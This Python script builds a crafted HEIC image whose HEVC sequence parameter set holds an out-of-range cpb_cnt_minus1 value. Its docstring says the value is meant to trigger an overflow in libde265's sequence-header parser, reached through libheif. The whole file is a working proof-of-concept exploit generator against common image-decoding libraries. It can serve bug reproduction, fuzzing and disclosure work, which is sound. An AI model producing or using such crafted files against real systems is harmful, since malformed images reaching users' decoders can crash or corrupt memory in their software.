#!/usr/bin/env python3
"""Build a minimal HEIC whose HEVC sequence header carries an HRD cpb_cnt_minus1.

The file is a real ISOBMFF/HEIF container (ftyp heic, hvc1 item, hvcC, ispe,
iloc, pitm). libheif copies the hvcC NAL units, length-prefixed, into the
buffer it passes to libde265. No slice is required: the overflow is in the
sequence-header parser, which runs before a picture is produced.
"""

import sys


class BitWriter:
    def __init__(self):
        self.bits = []

    def write(self, value, nbits):
        if nbits < 0:
            raise ValueError("negative width")
        for shift in range(nbits - 1, -1, -1):
            self.bits.append((value >> shift) & 1)

    def uvlc(self, value):
        if value < 0:
            raise ValueError("uvlc is unsigned")
        zeros = 0
        while (1 << (zeros + 1)) - 2 < value:
            zeros += 1
        if zeros:
            offset = value - ((1 << zeros) - 1)
            self.write(0, zeros)
            self.write(1, 1)
            self.write(offset, zeros)
        else:
            self.write(1, 1)

    def rbsp_trailing(self):
        self.write(1, 1)
        while len(self.bits) % 8:
            self.write(0, 1)

    def to_bytes(self):
        if len(self.bits) % 8:
            raise ValueError("bitstream is not byte aligned")
        out = bytearray()
        for i in range(0, len(self.bits), 8):
            byte = 0
            for bit in self.bits[i:i + 8]:
                byte = (byte << 1) | bit
            out.append(byte)
        return bytes(out)


def sps_nal(cpb_cnt_minus1):
    """HEVC SPS NAL whose VUI HRD count is cpb_cnt_minus1 (spec range is 0..31)."""
    w = BitWriter()
    w.write(0, 1)          # forbidden_zero_bit
    w.write(33, 6)         # SPS
    w.write(0, 6)          # nuh_layer_id
    w.write(1, 3)          # nuh_temporal_id_plus1

    w.write(0, 4)          # sps_video_parameter_set_id
    w.write(0, 3)          # sps_max_sub_layers_minus1 -> one sub-layer
    w.write(1, 1)          # sps_temporal_id_nesting_flag

    w.write(0, 2)          # general_profile_space
    w.write(0, 1)          # general_tier_flag
    w.write(1, 5)          # general_profile_idc (Main)
    w.write(1 << 1, 32)    # general_profile_compatibility_flag
    w.write(1, 1)          # general_progressive_source_flag
    w.write(0, 1)          # general_interlaced_source_flag
    w.write(1, 1)          # general_non_packed_constraint_flag
    w.write(1, 1)          # general_frame_only_constraint_flag
    w.write(0, 44)         # reserved zero bits
    w.write(93, 8)         # general_level_idc

    w.uvlc(0)              # sps_seq_parameter_set_id
    w.uvlc(1)              # chroma_format_idc (4:2:0)
    w.uvlc(64)             # pic_width_in_luma_samples
    w.uvlc(64)             # pic_height_in_luma_samples
    w.write(0, 1)          # conformance_window_flag
    w.uvlc(0)              # bit_depth_luma_minus8
    w.uvlc(0)              # bit_depth_chroma_minus8
    w.uvlc(0)              # log2_max_pic_order_cnt_lsb_minus4
    w.write(0, 1)          # sps_sub_layer_ordering_info_present_flag
    w.uvlc(0)              # sps_max_dec_pic_buffering_minus1
    w.uvlc(0)              # sps_max_num_reorder_pics
    w.uvlc(0)              # sps_max_latency_increase_plus1
    w.uvlc(0)              # log2_min_luma_coding_block_size_minus3
    w.uvlc(0)              # log2_diff_max_min_luma_coding_block_size
    w.uvlc(0)              # log2_min_transform_block_size_minus2
    w.uvlc(0)              # log2_diff_max_min_transform_block_size
    w.uvlc(0)              # max_transform_hierarchy_depth_inter
    w.uvlc(0)              # max_transform_hierarchy_depth_intra
    w.write(0, 1)          # scaling_list_enable_flag
    w.write(0, 1)          # amp_enabled_flag
    w.write(0, 1)          # sample_adaptive_offset_enabled_flag
    w.write(0, 1)          # pcm_enabled_flag
    w.uvlc(0)              # num_short_term_ref_pic_sets
    w.write(0, 1)          # long_term_ref_pics_present_flag
    w.write(0, 1)          # sps_temporal_mvp_enabled_flag
    w.write(0, 1)          # strong_intra_smoothing_enabled_flag
    w.write(1, 1)          # vui_parameters_present_flag

    w.write(0, 1)          # aspect_ratio_info_present_flag
    w.write(0, 1)          # overscan_info_present_flag
    w.write(0, 1)          # video_signal_type_present_flag
    w.write(0, 1)          # chroma_loc_info_present_flag
    w.write(0, 1)          # neutral_chroma_indication_flag
    w.write(0, 1)          # field_seq_flag
    w.write(0, 1)          # frame_field_info_present_flag
    w.write(0, 1)          # default_display_window_flag
    w.write(1, 1)          # vui_timing_info_present_flag
    w.write(1, 32)         # vui_num_units_in_tick
    w.write(1, 32)         # vui_time_scale
    w.write(0, 1)          # vui_poc_proportional_to_timing_flag
    w.write(1, 1)          # vui_hrd_parameters_present_flag

    w.write(1, 1)          # nal_hrd_parameters_present_flag
    w.write(0, 1)          # vcl_hrd_parameters_present_flag
    w.write(0, 1)          # sub_pic_hrd_params_present_flag
    w.write(0, 4)          # bit_rate_scale
    w.write(0, 4)          # cpb_size_scale
    w.write(0, 5)          # initial_cpb_removal_delay_length_minus1
    w.write(0, 5)          # au_cpb_removal_delay_length_minus1
    w.write(0, 5)          # dpb_output_delay_length_minus1

    w.write(0, 1)          # fixed_pic_rate_general_flag
    w.write(0, 1)          # fixed_pic_rate_within_cvs_flag
    w.write(0, 1)          # low_delay_hrd_flag (0 => cpb_cnt_minus1 is present)
    w.uvlc(cpb_cnt_minus1)
    for _ in range(cpb_cnt_minus1 + 1):
        w.uvlc(0)          # bit_rate_value_minus1
        w.uvlc(0)          # cpb_size_value_minus1
        w.write(0, 1)      # cbr_flag

    w.write(0, 1)          # bitstream_restriction_flag
    w.write(0, 1)          # sps_extension_present_flag
    w.rbsp_trailing()

    nal = w.to_bytes()
    if b"\x00\x00\x03" in nal:
        raise SystemExit("NAL contains an emulation-prevention sequence; libde265 would strip it")
    if len(nal) > 0xFFFF:
        raise SystemExit("NAL does not fit in an hvcC 16-bit length (%d)" % len(nal))
    return nal


def u32(n):
    return n.to_bytes(4, "big")


def u16(n):
    return n.to_bytes(2, "big")


def box(tag, payload):
    if len(tag) != 4:
        raise ValueError(tag)
    return u32(8 + len(payload)) + tag + payload


def fullbox(tag, version, flags, payload):
    return box(tag, bytes([version]) + flags.to_bytes(3, "big") + payload)


def heic(cpb_cnt_minus1):
    nal = sps_nal(cpb_cnt_minus1)
    ftyp = box(b"ftyp", b"heic" + u32(0) + b"mif1" + b"heic")
    hdlr = fullbox(b"hdlr", 0, 0, u32(0) + b"pict" + (b"\x00" * 12) + b"\x00")
    pitm = fullbox(b"pitm", 0, 0, u16(1))
    # offset_size=4, length_size=4, base_offset_size=0, one item, no extents.
    # The coded bytes the decoder sees are the hvcC headers, not iloc extents.
    iloc = fullbox(b"iloc", 0, 0, u16(0x4400) + u16(1) + u16(1) + u16(0) + u16(0))
    infe = fullbox(b"infe", 2, 0, u16(1) + u16(0) + b"hvc1" + b"\x00")
    iinf = fullbox(b"iinf", 0, 0, u16(1) + infe)
    ispe = fullbox(b"ispe", 0, 0, u32(64) + u32(64))
    hvcc = bytearray()
    hvcc.append(1)                  # configurationVersion
    hvcc.append(1)                  # general_profile_idc = Main
    hvcc += u32(0x40000000)
    hvcc += b"\x00" * 6
    hvcc.append(93)
    hvcc += u16(0xF000)
    hvcc.append(0xFC)
    hvcc.append(0xFC | 1)           # chroma_format_idc = 1
    hvcc.append(0xF8)               # bit_depth_luma = 8
    hvcc.append(0xF8)
    hvcc += u16(0)
    hvcc.append((1 << 3) | (1 << 2) | 3)  # lengthSizeMinusOne = 3
    hvcc.append(1)                  # numOfArrays
    hvcc.append((1 << 6) | 33)      # array_completeness, SPS
    hvcc += u16(1)
    hvcc += u16(len(nal))
    hvcc += nal
    ipco = box(b"ipco", ispe + box(b"hvcC", bytes(hvcc)))
    # Property indices are 1-based: ispe, then hvcC. Both essential.
    ipma = fullbox(b"ipma", 0, 0, u32(1) + u16(1) + bytes([2, 0x81, 0x82]))
    iprp = box(b"iprp", ipco + ipma)
    meta = fullbox(b"meta", 0, 0, hdlr + pitm + iloc + iinf + iprp)
    return ftyp + meta


def main():
    if len(sys.argv) != 3:
        raise SystemExit("usage: make_heic.py <cpb_cnt_minus1> <output.heic>")
    count = int(sys.argv[1], 10)
    blob = heic(count)
    with open(sys.argv[2], "wb") as fh:
        fh.write(blob)
    print("wrote %s (%d bytes, cpb_cnt_minus1=%d)" % (sys.argv[2], len(blob), count))


if __name__ == "__main__":
    main()
